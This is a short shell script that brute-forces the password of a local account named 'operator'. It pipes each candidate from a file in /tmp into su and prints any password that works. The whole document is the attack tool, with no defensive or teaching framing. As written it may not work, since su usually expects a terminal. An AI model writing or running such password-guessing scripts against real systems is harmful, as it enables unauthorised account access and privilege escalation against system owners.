#!/bin/sh
# Try a list of passwords against a local account through su.
for pw in $(cat /tmp/candidates.txt); do
    echo "$pw" | su operator -c "id" && echo "found: $pw"
done
